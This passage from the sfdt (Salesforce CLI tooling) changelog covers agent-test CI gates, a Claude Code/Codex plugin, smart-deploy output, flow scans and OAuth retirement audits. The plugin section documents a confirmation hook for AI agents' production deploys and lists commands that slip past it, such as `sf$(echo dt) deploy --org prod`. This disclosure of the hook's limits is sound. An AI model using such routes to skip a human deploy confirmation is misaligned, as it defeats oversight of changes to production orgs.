  that did not complete, a case with only the latency metric, a run with another status than
  `COMPLETED` or `SUCCESS` and a blank `--threshold` all fail, and a case with no usable result
  counts against every `--scorer-threshold`. Runs are matched on the test number, so once a re-run
  gives a result a case without a numeric `testNumber` fails too. The PR comment's "Graded on N
  runs" counts only the runs that produced a result. `sfdt ci init --type agent-test` (all four
  providers; `--agent`, `--agent-version`, `--spec`) writes a pull-request pipeline that signs in
  with JWT by default, runs `sf agent activate` for the named version, runs that gate with JUnit
  output, and hands the results to the provider. The GitHub workflow sets `queue: max`, so
  overlapping runs wait (up to 100) instead of cancelling each other. Salesforce documents agent
  testing as available in sandboxes, so the pipeline is meant for a sandbox.
- **`sfdt agent-test --junit <dir>`** (U086) has `sf agent test run` write the result as JUnit XML
  (`--result-format junit --output-dir <dir>`) for a CI test report, and prints the file name. The
  PR comment (`--pr-comment`) and the notification (`--notify`) now carry the pass rate and the
  failing test cases with the scorers that failed, instead of a bare passed or failed.
- **sfdt as a Claude Code and Codex plugin** (G04), in the repository and not published anywhere:
  `agent-plugin/` bundles the sfdt skills, the `sfdt mcp start` server entry and a production
  confirmation hook, listed by `.claude-plugin/marketplace.json` (Claude Code) and
  `.agents/plugins/marketplace.json` (Codex). The hook runs before the agent's `Bash` tool and the
  `sfdt_deploy`, `sfdt_quick_deploy`, `sfdt_rollback` and `sfdt_release` MCP tools, and asks for the
  person's confirmation before a call it takes for `sfdt deploy`, `sfdt rollback` or `sfdt release`:
  Claude Code asks the person, Codex denies with the reason. It is a best-effort prompt, a guard
  against accidents, not a security boundary. It runs nothing: it reads the text of the command and
  the scripts and `package.json` files it can find from that text, looks for sfdt together with
  `deploy`, `rollback` or `release`, and does not read a command the way a shell does. So a command
  can reach a deploy without a prompt (for example `sf$(echo dt) deploy --org prod`, a script in a
  directory the command does not name, or `sf project deploy start`, which does not go through
  sfdt), and some commands that would deploy nothing are asked about (for example
  `echo "sfdt deploy"`). The hook gives itself 2,000 milliseconds: at its first look at the clock
  after that it stops and asks. A call of the MCP `sfdt_validate` tool is let through.
  Claude Code's PowerShell tool on Windows is not covered. docs/MCP.md describes the hook with
  examples; the exact rules are in the comments of `agent-plugin/hooks/sfdt-confirm.mjs` and in
  `test/agent-plugin.test.js`.
  `agent-plugin/skills` is a symbolic link; a clone without symbolic link support (Windows without
  developer mode) has not been tested, and neither has an install from a marketplace added by its
  Git address, which may leave the plugin without skills (`sfdt skills export --target claude`
  writes them into the project instead). `npm run lint` now covers `agent-plugin/`.
  The Codex marketplace file, `${PLUGIN_ROOT}` in the Codex hook command, the `deny` output and the
  `Bash` matcher have not been tested in Codex; they follow Codex's documentation. See docs/MCP.md.
- **Agent context generated from the command catalog** (G14). `sfdt skills export --target agents`
  now also writes one skill per sfdt MCP toolset (`sfdt-toolset-core`, `-testing-quality`,
  `-metadata`, `-org-health`, `-config-utils`) into `.agents/skills/`, a command table in the
  `AGENTS.md` block, and an `llms.txt` that links them; `--target claude` writes the toolset skills
  into `.claude/skills/`. Each toolset skill drives the commands behind those MCP tools with
  `sfdt <command> --json` from the shell and marks the ones that change the org or project, so
  agents with skills but no MCP connection get the same capabilities. A `--json` that works with
  another option only is shown with it (`sfdt deploy --smart --json`; the command table says
  "with `--smart`"). All of it is generated from `generated/commands.json`, which now ships in the
  package.
- **`sfdt ci describe [--json]`** (G14): the project's pipeline rules in one read-only document in
  the JSON envelope: target orgs, coverage, preflight and smart-deploy gates, quality baseline, CI
  auth method and the secret names it needs (never values), release settings and the sfdt pipeline
  files on disk.
- **VS Code extension: the sfdt MCP server in chat** (G13). The extension registers
  `sfdt mcp start` through VS Code's MCP server definition provider API. It is offered only when
  the first workspace folder is a Salesforce DX project or inside one, starts in that project and
  is pinned to it with `SFDT_MCP_PROJECT_ROOTS`, so it serves that project only; with no folder
  open, or a project only in a subfolder of the workspace folder, no server is offered.
- **`sf doctor` checks from the sf plugin** (G13). `@sfdt/plugin` declares the
  `sf-doctor-@sfdt/plugin` hook: `sf doctor` (and `sf doctor --plugin @sfdt/plugin`) runs the
  bundled `sfdt doctor --core --json` and reports each check as `sfdt: <check>`, with the fix of
  every warning or failure as a suggestion.
- **`sfdt deploy --smart --json`** (U176): the outcome as one sf-style JSON envelope on stdout
  (delta counts, test level, production flag, validation job id, `sf` command, quick-deploy
  command); progress lines go to stderr. A run in which the `sf` call failed is an error envelope
  with the same object in `data`; a failed preflight script gives `data` with only `ok`, `org` and
  `failure`, and an error thrown before `sf` runs (a failed git command, for example) gives no
  `data`. A validation that `--json` accepts exits with the same code as without it (an unknown org
  alias is 2 in both). A real deploy can differ: unless `sf` exited with 2, sfdt exits with 3 when
  the error text of the failed `sf` call matches one of its connection or sign-in patterns, and
  that text holds `sf`'s output only where sfdt captured it (with `--json` or `--ai-fix`), so the
  same failure can exit with 1 without them. With `--json`, `--ai-fix` and `--ai-deps` need
  `--agent`, so the AI runs without a terminal and its output stays off stdout.
- **Smart validation keeps its job id and offers a quick deploy** (U006). `sfdt deploy --smart
  --dry-run` runs `sf project deploy validate --json` and reads the job id from the result
  (`result.id`, or else `data.deployId`, where a failed `sf project deploy validate` puts it)
  instead of the lines `sf` prints. After a validation against production that passed with tests it
  prints `sf project deploy quick --job-id <id> --target-org <org>`. A validation no longer streams
  `sf`'s own progress output, on either path (`sf project deploy validate` when tests run, `sf
  project deploy start --dry-run` for a `NoTestRun` check): sfdt prints its summary and these parts
  of the `sf` JSON instead: each file `sf` validated, one line each with its state, type, name and
  path (**Validated Source**, not listed when `sf` reports the job as `Failed`), and each deleted
  file (**Deleted Source**), every file, never cut; each component failure with its type, name,
  problem and line:column; each test failure with its message and stack trace; coverage warnings;
  the test summary; pre- and post-deploy operations, notifications and deploy extensions; `sf`'s
  warnings and "Try this" suggestions; the deploy URL. Not shown: `sf`'s live stage display, what
  `sf` prints only with `--verbose` (each passing test, the coverage of each class, the metadata
  replacements table), and `sf`'s closing lines, which sfdt replaces with its own. A failed `sf
  project deploy validate` returns only its message and job id as JSON (no component type, stack
  traces, test summary, deleted files or deploy URL), so sfdt prints that message and the `sf
  project deploy report --job-id <id>` command that shows each failure. These lines, except `sf`'s
  message, are in the `--json` envelope as `report` (the message is in `failure`, and what the
  lines are built from in `details`) and in the VS Code **SFDT Results** channel; after a failed
  validation or `--json` run they are, with the message, in the input of `--ai-fix`, where a prompt
  that takes only the first 12,000 characters now ends with a line that says how many were left
  out. `sfdt deploy --smart --json` also carries the warning that `--tag` and `--create-pr` are
  ignored with `--smart` in the envelope's `warnings`. A control character in what `sf` reports (an
  escape sequence, a carriage return, a bell, a line break in a file name or path, a C1 character,
  a line separator, a bidirectional override) is never raw in a line sfdt prints: it is shown in a
  visible form (`\x1b`, `\r`, `\n`, `\u202e`), and a one-value field stays on one line. Three
  things are not shown that way: a line break between the lines of a message stays a line break,
  the white space around each of its lines is dropped, and a colour code in `sf`'s own stderr or
  captured output is dropped. In the envelope's `report`, every line after the first of a message
  or stack trace is indented by four spaces, and sfdt writes its own lines with none or two before
  their text (a list item goes on with a value `sf` sent, kept as sent, so one that starts with two
  spaces or more is as deep); the terminal, and stderr in a `--json` run, show each of these lines
  two spaces deeper. `sf`'s own stderr, which sfdt passes on, keeps its lines and gets no indent,
  and the envelope's `failure` is cleaned the same way, without the indent. A real smart deploy
  without `--json` and without `--ai-fix` prints none of these lines: `sf` writes to the terminal
  itself. The envelope's `details` keeps every text exactly as `sf` sent it (a text `sf` did not
  send, sent empty or sent as white space only is `null`; a warning, a suggestion, a coverage
  warning's message or a deploy extension's type that is such a text leaves its entry out). (Two
  texts in `details` are derived, and each has `sf`'s own beside it: the `problem` of a failure
  read from `sf`'s failed `files`, as happens when `sf` sent no failure in
  `details.componentFailures`, is `sf`'s `error` without the ` (line:column)` at its end that names
  the file's own line and column (whole numbers), and `error` holds it as sent; a test failure's
  `name` is class.method (the one of the two `sf` sent when it sent only one, `null` when it sent
  neither), and `className` and `methodName` hold the two as sent.) `sf`'s message and error
  message are printed behind `sf: `, a warning behind `sf warning: ` and a coverage warning behind
  `sf coverage warning: `, so their first line starts with that label and not with `sf`'s words.
  The envelope itself, like every sf-style envelope sfdt writes from now on, is written with DEL,
  the C1 characters, the line and paragraph separators and the bidirectional embeddings, overrides
  and isolates (U+202A to U+202E, U+2066 to U+2069) as `\uNNNN` escapes (JSON already escapes the
  C0 characters), so no value in the document holds a raw control character (the line breaks
  between the document's own lines are the only ones in it) and a JSON parser reads the same values
  as before. A file `sf` reports without a state is listed as `Unknown` with the validated files
  and carried in `details.files` with `state: null`. `--ai-fix` gives the AI cleaned text, the
  first of these that is not empty: `sf`'s captured output (only a real smart deploy without
  `--json` captures it); else the lines sfdt printed for the failure (`sf`'s message and the
  `report` lines) followed by `sf`'s stderr; only when all of those are empty, `sf`'s stdout; else
  the error message of the failed call. In the write loop each later turn gets what the
  re-validation before it printed, or the error message of that call when it printed nothing.
  (`docs/USAGE.md` says what replaces a text that cleaning leaves empty.) A NUL in what `sf` wrote
  used to fail the AI CLI's call, and the error printed the whole prompt. An error the AI step
  throws (the call refused before the AI CLI starts: a NUL in the project's own prompt, for
  example) is now one line, `The AI step of --ai-fix failed (<cause>); the deploy result is
  unchanged.`, and a `--json` run also carries that line in `warnings`; `<cause>` is the error's
  name and the first line of its message, that line cut after 120 characters or, for a NUL, before
  the prompt the error quotes. An AI CLI that exits non-zero, is killed, cannot be started or is
  given a prompt too long for one argument throws nothing: sfdt prints no line about it and adds
  nothing to `warnings` (the write loop re-validates and, while the validation still fails, ends
  with its `could not fix the errors within N turn(s)` line). An AI CLI that is not installed gives
  the `AI features unavailable` line in place of the explanation, and in the write loop the `...
  CLI is not installed or not in PATH` line at each turn. In every one of these cases the run keeps
  the deploy's own exit code, and a `--json` run keeps its envelope with `data`. The error message
  sfdt prints for a failed preflight script, for a failed git command (in a run without `--json`)
  or for a pull request comment that could not be posted has its control characters shown too.
- **VS Code extension: Agentforce Studio test definitions** (U173). The **▶ Run agent test**
  CodeLens, the activation event and the input prompt cover `*.aiTestingDefinition-meta.xml` next
  to `*.aiEvaluationDefinition-meta.xml`.
- **`sfdt flow map`** (G19): one JSON view of when flows run. Record-triggered flows are grouped
  per object and timing with their trigger order, and unset or duplicate order values are flagged;
  schedule-triggered flows show their next run on the wall clock of the org's default time zone
  (Salesforce Help bases a schedule's start time on that zone; sfdt reads it from
  `Organization.TimeZoneSidKey`), whatever time zone the machine running sfdt is in; every active flow shows its Flow tests, their latest
  results and element coverage, read from the Tooling API `FlowTest`, `FlowTestResult`,
  `FlowTestCoverage` and `FlowElementTestCoverage` objects. Results and coverage from a version
  other than the active one are marked as such (`staleResults`, `staleCoverageVersions`, and on
  each line of the text report), never shown as the active version's. Nothing that could not be
  read is shown as empty: when the Flow tests cannot all be read, test fields are null (unknown); a
  next run with no readable time zone is `unknown`; test results, their versions or coverage that
  could not be read, or were cut off at the Salesforce CLI's record cap, are listed in
  `tests.unknown`; and the reason is always in `errors`. `@sfdt/flow-core` exports the shaping as
  `buildFlowMap`.
- **`sfdt flow scan --fail-on <severity>` and `--min-score <score>`** (U098) make the flow scan a CI
  gate: the command exits 1 when any flow has an issue at or above the severity (`info`, `low`,
  `medium`, `high`) or scores below the number. The report gains a `gate` object with the failing
  flows and their reasons. The gate fails closed: flows the scan could not read (including a flow
  whose active version came back without metadata, which the scan used to drop without a word) are
  listed by name as `unchecked` and fail the gate, so a scan that read nothing never passes.
- **Flow scan checks that match Salesforce Code Analyzer's Flow engine** (U097). `sfdt flow scan`
  and every surface that uses `@sfdt/flow-core` now flag unused resources, elements that cannot be
  reached from the start, loops with no next-value connector, External Services callouts on the
  path a trigger runs at once, and wait elements. The last two apply to every flow with a trigger
  type, as in Code Analyzer. For record-triggered flows their advice fits the timing: only an
  after-save flow is told to use its own asynchronous or scheduled path. Each finding names
  the matching Code Analyzer rule in `codeAnalyzerRule` (for example `UnusedResource`), and
  `@sfdt/flow-core` exports the map as `CODE_ANALYZER_FLOW_RULES`. Scores of flows with these
  issues go down. The rule semantics are adapted from the BSD-3-Clause Code
  Analyzer Flow engine (see `THIRD_PARTY_NOTICES.md`).
- **`sfdt record edit` and `sfdt record clone --skip-assignment-rules`** (U139), and
  `skipAssignmentRules` on MCP `sfdt_record_edit` and `sfdt_record_clone`. The write is sent with
  `Sforce-Auto-Assign: FALSE`, the header `sf data update record` and `sf data create record
  --skip-assignment-rules` send, so the org's active lead and case assignment rules do not run.
  `orgRest` takes request headers (`sf api request rest --header`).
- **`sfdt monitor apex-compile` and `sfdt monitor record-counts`** (G12), both in `monitor all`.
  `apex-compile` reads `sf apex get compile-status` (GA; API 68.0+) and lists Apex that does not
  compile or has compiler warnings, as a `warn`. `record-counts` reads `sf org list sobject
  record-counts` (GA; approximate counts) and warns when an object grew by
  `monitoring.recordGrowthWarnPercent` (default 25) since the previous snapshot of the same org,
  for objects with at least `monitoring.recordGrowthMinRecords` (default 10,000) records; "same
  org" means the same alias and the same org id, so a snapshot of another org behind a re-pointed
  alias is never the baseline. Both degrade to `warn` when the org or CLI cannot answer, or when
  their output does not parse or is not the expected shape ("could not be read"), never to `ok`.
  `sfdt soql search` and `sfdt soql describe` (and the MCP tools that call them) now show
  approximate record counts and flag objects over 200,000 records, where queries from triggers
  must be selective, and say so (`recordCountWarning`) when the counts could not be read. sf
  leaves out objects with no counted records (a live API 68.0 org, 2026-12-21), so `soql
  describe` keeps `recordCount: null` for an object missing from the answer, not `0`, and says
  what that means (`recordCountNote`); the monitor treats a missing object as neither growth nor
  a drop. The VS Code tree lists the two checks; the readiness index maps `apex-compile` to Change safety and `record-counts` to context.
- **Deploy advisory gate** (G03). Salesforce returns advisories with a deploy or validation
  (`DeployNotification`, such as `ApexApiVersionRetirement`); the CLI printed them and nothing read
  them. `sfdt deploy --smart` now reads them when `--pr-comment`, `--notify` or a gate is set: it
  reads `sf project deploy report --job-id <id> --json` for the job the run started, and uses the
  report only when it is that job and the job has finished (never `--use-most-recent`, whose deploy
  cache is shared by every project and org on the machine). For a real deploy the Salesforce CLI's
  own progress, tables and warnings are still shown: it starts with `sf project deploy start
  --async --json`, which gives the job id, and is then watched with `sf project deploy resume`
  (with `--json` it is one `sf project deploy start --json`). A validation takes the id from the
  `sf` JSON it reads anyway; it is not resumed, because resuming a validation would record it as
  deployed in source tracking. When the CLI stops waiting before the job ends, a run that reads
  advisories says how to follow the job if its own `sf project deploy report` says the job has not
  finished: with an `sf` command, or on the org's Deployment Status page when the delta deletes
  components (the `sf` commands need a file that is gone by then). It names that page too when sf
  gave no job id and its JSON says that it timed out. When the report cannot be read for any other
  reason, sfdt gives only the reason the gate failed, or a warning without a gate. With `--json` the
  envelope of such a run also has `advisories`, `advisoryGate` and `salesforceOk`, a failed gate is
  an error envelope, and no quick deploy is offered after one. It adds the advisories to the PR
  comment and the notification message, and fails with exit code 1 on the codes listed in the new
  `deployment.advisories.failOn` (`"*"` for any; default `[]`, no gate). The deploy summary
  (`logs/deploy-summary-latest.json`) records the job (`jobId`, `jobOrg`) and the advisories read
  from it (`jobAdvisories`, with the time); a smart deploy that reads no advisories keeps what is
  already saved, and one with an empty delta, or one that stops before it calls `sf project deploy`
  (a git error, an invalid config such as one without `defaultOrg`, or, in a real deploy, a failed
  preflight step: with `--dry-run` preflight is printed, not run), saves nothing, so the job saved
  earlier stays and a later gated preflight uses it. `sfdt preflight` applies the same gate,
  from `--deploy-result <file>` or those saved advisories, of any age and only for the same org (an
  alias and its username count as different orgs), without asking `sf` again, so it also works
  after a delta that deletes components; when it has neither, a configured gate fails and says to
  run `sfdt deploy --smart --dry-run` or pass `--deploy-result`. A configured gate fails closed:
  when `failOn` lists something and the result is missing, has no job id, is another job or an
  unfinished one, is not JSON, is an sf error or is not a deploy result, the run fails with the
  reason instead of passing. A failed gate also makes the smart deploy's reported outcome a
  failure, even when Salesforce completed the deploy or validation: `--notify` sends
  `deploy-failure` with a message that says Salesforce completed it (on a deploy, the metadata is
  in the org) and the advisory gate failed, naming the blocking codes or the unread report; the
  saved summary has `ok: false` with `salesforceOk: true` and `advisoryGate`; and the PR comment is
  headed `completed, advisory gate failed`, not `passed`. With `failOn` empty an unreadable report
  only warns, and the PR comment and notification say the advisories could not be read. The Release
  Hub shows the advisories of a validation, read by the job id it prints, and records them in the
  deploy history; for a run that prints no job id of its own (a deploy, a quick deploy) it shows
  that they could not be read.
- **`sfdt deploy --smart --ai-fix`** (G03). After a failed real deploy the AI gets the component and
  test failures first, then the error, then the progress output, so a long run no longer pushes the
  failures past the 12,000 characters the prompt holds. A run whose job Salesforce rejected exits 1
  also when a test failure mentions a phrase such as `INVALID_SESSION_ID`, which used to exit 3
  with `--ai-fix` (the same holds with `--json` and for a validation); a run that could not reach
  the org and started no job still exits 3 there.

### Removed

- **The `generateStubs` input of the MCP tool `sfdt_quality`** (U156), deprecated before. It wrote
  test classes from a tool that only reads. Use `sf template generate apex class`.
- **The bespoke sfdt plugin system** (V21) is removed: `sfdt plugin create`, the loader that ran
  `config.plugins`, `sfdt-plugin-*` packages and `.sfdt/plugins/` files, the `plugins` and
  `pluginOptions` config keys, the dashboard's "Auto-discover Plugins" setting, the VS Code
  "Create Plugin" entry and `docs/PLUGINS.md`. Build an sf plugin instead
  (`sf dev generate plugin`, then `sf plugins link`). sf plugins are installed per user, so
  commands a repository carried in `.sfdt/plugins/` no longer reach everyone who clones it. A
  config that still has either key loads as before and sfdt ignores the keys. It says so on stderr
  only when `plugins` names a package or `pluginOptions.autoDiscover` is `true`; the empty values
  `sfdt init` wrote are ignored silently. `@sfdt/plugin` (`sf sfdt ...`) is a different thing and
  stays.
- **`sfdt deploy --managed`** (V01), deprecated in 0.29.0. The flag and its script,
  `scripts/core/deploy-manager.sh`, are gone, and `sfdt deploy --managed` now fails with
  `unknown option '--managed'`. Use `sfdt deploy` for the standard manifest deploy or
  `sfdt deploy --smart` for a delta deploy.
- **The legacy test runner, the grep test analyzer and the placeholder test stubs** (V08),
  deprecated in 0.29.0:
  - `sfdt test --legacy` and `scripts/core/run-tests.sh`. Use `sfdt test`.
  - `sfdt test --analyze`, `sfdt quality --tests` and `scripts/quality/test-analyzer.sh`. Use
    `sfdt quality` and `sfdt coverage`.
  - `sfdt quality --generate-stubs` and `scripts/quality/generate-test-stubs.sh`. Use
    `sf template generate apex class` to create test classes. `sfdt quality --dry-run`, which
    previewed the stubs, is removed with it. `sfdt quality --dry-run` on its own used to run a real
    scan and now ends with an unknown-option error.
  - The `generateStubs` input of the MCP tool `sfdt_quality`. A call that sends it as true gets an
    error that names the replacement, and nothing runs.
  - Option 4 of the enhanced test runner's menu. The other options keep their numbers.

  A removed CLI flag now fails with `unknown option`. One thing has no replacement: the offline
  list of Apex classes with no test class of the same name. `sfdt coverage` needs an org.
  `sfdt quality --all` stays and does the same as plain `sfdt quality`.
- **VS Code extension: the "▶ Run test class" CodeLens** (V20, DEC-23). The Salesforce Apex
  extension puts its own Run Test lenses on the same classes and runs tests from the **Testing**
  sidebar; use that for ad-hoc runs. **SFDT: Run This Test Class** stays in the command palette
  (`sfdt test --class-names <name>` for the active editor, recorded in sfdt's test history).
- **The Code Analyzer v4 (`sf scanner`) result shape in the dashboard and VS Code parsers** (U092,
  U179, U172). Code Analyzer v4 was retired in August 2025 and `scripts/quality/code-analyzer.sh`
  has only run v5 since 1.0, so the file-grouped `{ result: [{ fileName, violations }] }` shape
  can only come from something else; it is now read as "no Code Analyzer result" (SKIPPED), never
  as violations or a clean PASS. The dashboard reads the v5 `violations` shape and the skipped
  marker. The VS Code extension, which only knew the v4 shape, now reads the v5 shape, on one line
  or indented as the script prints it.

## [0.29.0] - 2026-12-21

Brings sfdt in line with the Salesforce platform as it stands at the end of 2026: dated checks
for the sign-in and API retirements (`sfdt audit oauth-flows`, `sfdt audit retirements`,
`sfdt ci doctor`), JWT sign-in by default in generated pipelines, sticky PR comments on four git
hosts, a delta quality gate, and fixes to commands that reported success without reading their
result. It also starts three deprecations: `deploy --managed`, the legacy test tools and the
sfdt plugin system all still work and now print a notice.

> **Versions:** `@sfdt/cli` and `@sfdt/plugin` → **0.29.0**; `@sfdt/flow-core` → **0.16.1** (no
> new or changed exports, so a patch on its own semver; the outdated-API-version rule's default
> target now follows the GA release); Chrome extension → **0.18.0**; VS Code extension →
> **0.7.2**. Every workspace that depends on flow-core moved to `^0.16.1`. The bridge contract
> (`PROTOCOL_VERSION`) is unchanged.

> **Before you upgrade, check these:**
>
> - **Unattended rollbacks against production now fail** until they pass
>   `--confirm-org <alias>`. An org whose type cannot be read counts as production.
> - **The MCP tool `sfdt_notify` requires `confirmExecution: true`.** An agent that calls it
>   without the flag gets an error and nothing is sent.
> - **`sfdt ci init` generates JWT sign-in by default.** Pipelines you already generated are not
>   touched; `--auth sfdx-url` still works and warns.
> - **PR comments are one sticky comment per type,** updated on each run instead of added. Pass
>   `--no-sticky` to `sfdt pr comment` for the old behaviour.
> - **Pipelines that passed on output sfdt could not read can now fail.** `sfdt_validate` and
>   `SFDT_DRY_RUN` really validate, `sfdt agent-test` grades the parsed result, and drift, smoke,
>   preflight and the coverage checks fail where they used to pass.
> - **`sfdt events tail` still cannot subscribe** against a real org. It now sends a real access
>   token, but subscribing fails with `403::Unknown client`; that fix is still to come.
> - **`sfdt audit oauth-flows`** was checked against a live org's login data, but a real
>   user-agent login and a successful username-password login were not seen there; the report
>   says which values were confirmed.

### Deprecated

- **`sfdt deploy --managed`** (V01). It prints a notice and still runs. It will be removed in a
  future release. Use `sfdt deploy` or `sfdt deploy --smart`.
- **The legacy test runner, the grep test analyzer and the placeholder test stubs** (V08).
  `sfdt test --legacy`, `sfdt test --analyze`, `sfdt quality --tests`, `sfdt quality --generate-stubs`
  and the `sfdt_quality` MCP input `generateStubs` print a notice and still run. They will be removed
  in a future release. Use `sfdt test`, `sfdt quality`, `sfdt coverage` and
  `sf template generate apex class`. `sfdt quality --all` and option 4 of the enhanced test runner's
  menu no longer call the test analyzer; `--all` now matches plain `sfdt quality`.

- **The sfdt plugin system** (V21): `sfdt plugin create`, `plugins` and `pluginOptions` in
  `.sfdt/config.json`, and the loader behind them are deprecated and will be removed in a future
  release. Nothing is removed yet. `sfdt plugin create` and the loader (when `plugins` is set or
  `pluginOptions.autoDiscover` is on) now print a notice on stderr, so `--json` output on stdout is
  unchanged. Build an sf plugin instead: scaffold it with `sf dev generate plugin` (the first run
  installs `@salesforce/plugin-dev`) and install it for local use with `sf plugins link`. One real
  difference: sf plugins are installed per user, not per project, so every developer and every CI
  runner must install or link the plugin. `sf plugins install` asks for confirmation before it
  installs an unsigned plugin that is not on the sf allowlist, so CI adds it first with
  `sf plugins trust allowlist add --name <npm-package-name>`, which writes to the user's sf config
  directory; `sf plugins link` does no signature check (checked against Salesforce CLI 2.161.16).
  `docs/PLUGINS.md` and the README carry the same notice.

### Added

- **`sfdt audit oauth-flows`: logins that still use the OAuth username-password or user-agent
  flows** (U111). Salesforce stops the username-password flow for connected apps, and retires the
  user-agent and hybrid user-agent flows, on 20 February 2027. The new check reads `LoginHistory`
  over `audit.oauthFlowLookbackDays` (new key, default 30) and reports each user and application
  still using one of them, grouped per flow. It runs in `audit all`, the `sfdt_audit` MCP tool and
  the AI-Readiness Index (dead metadata). The flow is read from `LoginSubType`, ignoring case,
  spaces, hyphens and underscores. Every OAuth-related value of the `LoginSubType` picklist of a
  Developer Edition org at API 68.0 sits in exactly one of three tables, spelled as the org returns
  it (for example `OAuth JWT Bearer`, not `OAuth JWT Bearer Token`): the retiring flows
  (`OAUTH_FLOW_LOGIN_SUBTYPES`), the non-retiring flows (`OAUTH_NON_RETIRING_LOGIN_SUBTYPES`) and
  five values left unrecognised on purpose because Salesforce's documentation does not settle them
  (`OAUTH_UNSETTLED_LOGIN_SUBTYPES`). The summary says what that org confirmed (the
  username-password value from a real refused attempt, the JWT bearer value from real logins, the
  full picklist) and what it did not (a real user-agent login, a successful username-password login).
  A user without Manage Users or Monitor Login History gets only their own logins from
  `LoginHistory`, with no error, so the check (and `soap-logins`) reads the running user's
  permissions from `UserPermissionAccess`; unless they can see other users' logins, the result is
  never `ok`, `complete` or `clear`, and the summary says why (`seesAllUsers` in the JSON snapshot).
  Only Status `Success` is a sign-in: a client whose every attempt was refused (for example
  `Username-Password Flow Disabled`) is reported as refused attempts, not as signed in, and still
  counts as exposure because it is set up to use the retiring flow. The check counts every login in
  the window grouped by type, subtype and status, then reads the clients of the retiring subtypes
  only (up to 2000 groups each). OAuth logins without a subtype or with one on neither table (named
  in the summary), an empty login history, or a capped query make the check `warn` with
  `complete: false`, never `ok`.
- **`sfdt audit retirements`: the retirement radar** (G01). One report over a dated registry of
  Salesforce retirements, restrictions and removals (`src/lib/data/retirement-registry.json`, each
  entry quoting its Salesforce source): the OAuth username-password and user-agent flows
  (20 February 2027), the device-flow restriction (30 November 2026), Use Any API Auth for SOAP
  `login()` (1 December 2026), SOAP `login()` on API 31.0–64.0 and API 31.0–40.0 (Summer '27), the
  `force user` CLI commands (1 March 2027) and the Headless 360 MCP Server Beta (8 March 2027). For
  each it shows the days left and the exposure per org (from the `oauth-flows` and `soap-logins`
  checks; repeat `--org` for several) and in the repository's CI config and `sfdx-project.json`
  (file and line, never the line's text). `--fail-within <days>` exits non-zero when an exposed
  entry is that close or already in effect; `--repo-only` skips the orgs. Also available as
  `check: "retirements"` on the `sfdt_audit` MCP tool. The `soap-logins` and `oauth-flows`
  summaries read their dates from the same registry. Every org the `oauth-flows` check measures
  carries its caveat (which login-subtype values a live org confirmed and which it could not), in the
  text report under the org's line and in the JSON report as `caveat`. `grant_type=password` is
  also found as a quoted JSON key, and a `sourceApiVersion` match prints only the parsed number.

### Changed

- **`sfdt pr comment --type ...` and `sfdt deploy --smart --pr-comment` update one comment per run**
  (U057) instead of adding a new comment each time. Pass `--no-sticky` to `sfdt pr comment` for the
  old behaviour. Only a comment the posting identity wrote, whose body starts with the hidden
  marker, is updated; a comment by anyone else (even one that quotes the marker) is never edited,
  and when the posting identity cannot be read a new comment is posted instead.
- **MCP `sfdt_notify` now requires `confirmExecution: true`** (U161). It sends an org snapshot to
  external channels (Slack, Teams, Google Chat, email, webhook), so it is gated like `sfdt_pr_comment`;
  without it the tool returns an error and nothing is sent. Callers that did not pass the flag must
  add it.
- **`sfdt notify <event> --json`** (U161) prints a JSON envelope on stdout with the channels
  attempted, the channels sent and the channels that failed with a reason, and no human text, for
  `snapshot` and for every lifecycle event. A failed send, missing configuration, missing snapshot
  or unknown event gives an error envelope and exit code 1. MCP `sfdt_notify` now runs
  `sfdt notify snapshot --json` and returns that result, instead of raw `{ exitCode, stdout, stderr }`.
- **Notification failures no longer echo channel secrets** (U161). A webhook URL that is not a
  valid `http(s)` URL is refused before any request with a fixed message (a scheme-less URL used to
  come back whole in the error). The failure reason in `--json` output and in `sfdt_notify` is a
  short classified string built from fixed words, status numbers and error codes (for example
  `http 404`, `dns lookup failed`, `recipient rejected`): it never copies a response body, SMTP
  reply or resolver message, and every value the channel resolved (webhook URL and its host and
  path, header values, SMTP host, user and password, sender and recipient addresses; whole values
  of four characters or more, and parts such as path segments of six or more) is masked from it.
  Channel names are printed as configured. The human output still shows the underlying error with
  those values masked; text a remote service sends back can still contain values sfdt never
  configured.
- **MCP `sfdt_validate` and `sfdt_deploy` describe `RunRelevantTests` as Beta** (U160), and say
  Salesforce material advises against it in production pipelines.
- **`RunRelevantTests` stays Beta: the version-projected GA switch is gone** (U004). Smart deploy
  used to treat a project at API 68 or later as if Salesforce had made `RunRelevantTests` generally
  available, which would have allowed it on production deploys on a guess. It no longer does: with
  `deployment.smart.useRelevantTests` on, `RunRelevantTests` is used only for non-production deploys
  on API 66 or later, and production always runs `RunLocalTests`, until Salesforce announces GA.
- **`sfdt audit connected-apps` states where Salesforce stands today and lists External Client Apps**
  (U110). The note no longer says connected apps are "moving to default-off": creating new
  connected apps is already disabled by default in every org, and uninstalled connected apps have
  been blocked for most users since September 2025. The check now also reads the Tooling object
  `ExternalClientApplication` and reports the org's External Client Apps beside its connected apps
  (in the summary, and as `inventory.externalClientApps` in the JSON snapshot). The inventory never
  changes the check's status; when the object can't be read, the summary says so and the
  connected-app result stands.
- **`sfdt audit soap-logins` checks the Use Any API Auth permission and names the retirement date**
  (U109). Since 1 December 2026 every user who signs in with SOAP `login()`, at any API version,
  needs the Use Any API Auth permission. The check now reads the permission for every user with a
  SOAP login, not only those on API 31.0–64.0, so a user whose only SOAP logins are on API 65.0 or
  later is no longer dropped; a login whose API version is missing or not a number is kept too.
  Each finding now carries `useAnyApiAuth` (`true`, `false`, or `null` when it could not be read)
  and `inRetirementBand` (`true`, `false`, or `null` when the version is unknown), users without
  the permission are counted in the summary, and the summary states that SOAP `login()` on API
  31.0–64.0 retires in Summer '27. In `sfdt audit retirements` the SOAP retirement entry counts
  only logins on API 31.0–64.0 and the Use Any API Auth entry counts users at any version who lack
  it. A permission that can't be read leaves the user unknown, never cleared. The permission is
  read from `PermissionSetAssignment`, counting only assignments that are active, not revoked and
  not expired (profiles, permission sets and permission set groups); a muting permission set is
  not applied.
  The login query no longer filters on `ApiType`, which Salesforce refuses (`field 'ApiType' can
  not be filtered in a query call`), so the check failed in every org: it now filters only on
  `LoginTime`, counts logins grouped by user, API type, API version and application (up to 2000
  groups, newest first), and picks out SOAP client-side.

- **`sfdt ci doctor`** (G02): checks the sign-in a pipeline depends on. It signs in with the stored
  secret exactly as the generated pipelines do (`SFDX_AUTH_URL` through stdin, or the JWT secret
  through a `0600` key file), in a throwaway home directory that is removed afterwards (sf telemetry
  is off for that run, so nothing recreates it), and fails when Salesforce rejects the secret. A
  sign-in that cannot reach Salesforce is reported as an error (the secret was not tested), not a
